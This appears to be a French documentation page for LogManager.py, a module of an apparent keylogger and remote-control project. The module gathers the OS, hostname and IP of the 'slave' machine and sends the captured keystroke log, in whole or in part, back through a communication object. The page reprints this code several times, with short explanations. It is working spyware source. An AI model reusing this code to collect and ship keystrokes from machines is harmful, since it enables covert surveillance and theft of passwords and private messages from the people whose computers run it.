## LogManager

Ce fichier regroupe toutes les fonctions relatives à la gestion des logs. Il n'est pas à confondre avec le fichier KeyLogger.py

La totalité du fichier LogManager.py:

<details>

<summary>LogManager</summary>

```python
import platform
import socket


def save_host_log(target):
    hostname, ip = get_data()
    try:
        file = open("logs/sysinfo.txt", "w")
        file.write("Operating system: " + platform.system() + " " + platform.release() + '\n')
        file.write("Hostname: " + hostname + '\n')
        file.write("ipv4: " + ip + '\n')
        file.close()
    except OSError:
        target.send("Unable to open 'sysinfo.txt' file. The resource is probably busy".encode('utf-8'))


def send_key_log(com, lines=0):
    content = []
    try:
        file = open("logs/key_log.txt", "r")
        for line in file.readlines():
            content.append(line)
        file.close()
    except OSError:
        com.send_message("Unable to open 'key_log.txt' file. The resource is probably busy")

    if lines != 0:
        com.send_all(content[-lines:])
    else:
        com.send_all(content)


# Getting host data learnt from: https://www.geeksforgeeks.org/display-hostname-ip-address-python/
def get_data():
    try:
        hostname = socket.gethostname()
        ip = socket.gethostbyname(hostname)
        return hostname, ip
    except socket.error:
        return "", ""

```

</details>

***

### Fonctions

* ### get_data()

Cette fonction permet simple de récupérer le nom d'hôte ainsi que l'adresse ip de la machine esclave via 'socket'

<details>

<summary>get_data</summary>

```python
def get_data():
    try:
        hostname = socket.gethostname()
        ip = socket.gethostbyname(hostname)
        return hostname, ip
    except socket.error:
        return "", ""
```

</details>

* ### save_host_log(target)

Cette fonction enregistre dans un fichier des informations relatives à la machine esclave

<details>

<summary>save_host_log</summary>

```python
def save_host_log(target):
    hostname, ip = get_data()
    try:
        file = open("logs/sysinfo.txt", "w")
        file.write("Operating system: " + platform.system() + " " + platform.release() + '\n')
        file.write("Hostname: " + hostname + '\n')
        file.write("ipv4: " + ip + '\n')
        file.close()
    except OSError:
        target.send("Unable to open 'sysinfo.txt' file. The resource is probably busy".encode('utf-8'))
```

</details>

* ### send_key_log(com, lines=0)

send_key_log permet l'envoi (partiel ou total) du contenu du fichier du key logger

```python
if lines != 0:
        com.send_all(content[-lines:])
    else:
        com.send_all(content)
```

On utilise l'object CommunicationManager afin d'envoyé la totalité du contenu du fichier en une fois

<details>

<summary>send_key_log</summary>

```python
def send_key_log(com, lines=0):
    content = []
    try:
        file = open("logs/key_log.txt", "r")
        for line in file.readlines():
            content.append(line)
        file.close()
    except OSError:
        com.send_message("Unable to open 'key_log.txt' file. The resource is probably busy")

    if lines != 0:
        com.send_all(content[-lines:])
    else:
        com.send_all(content)
```

</details>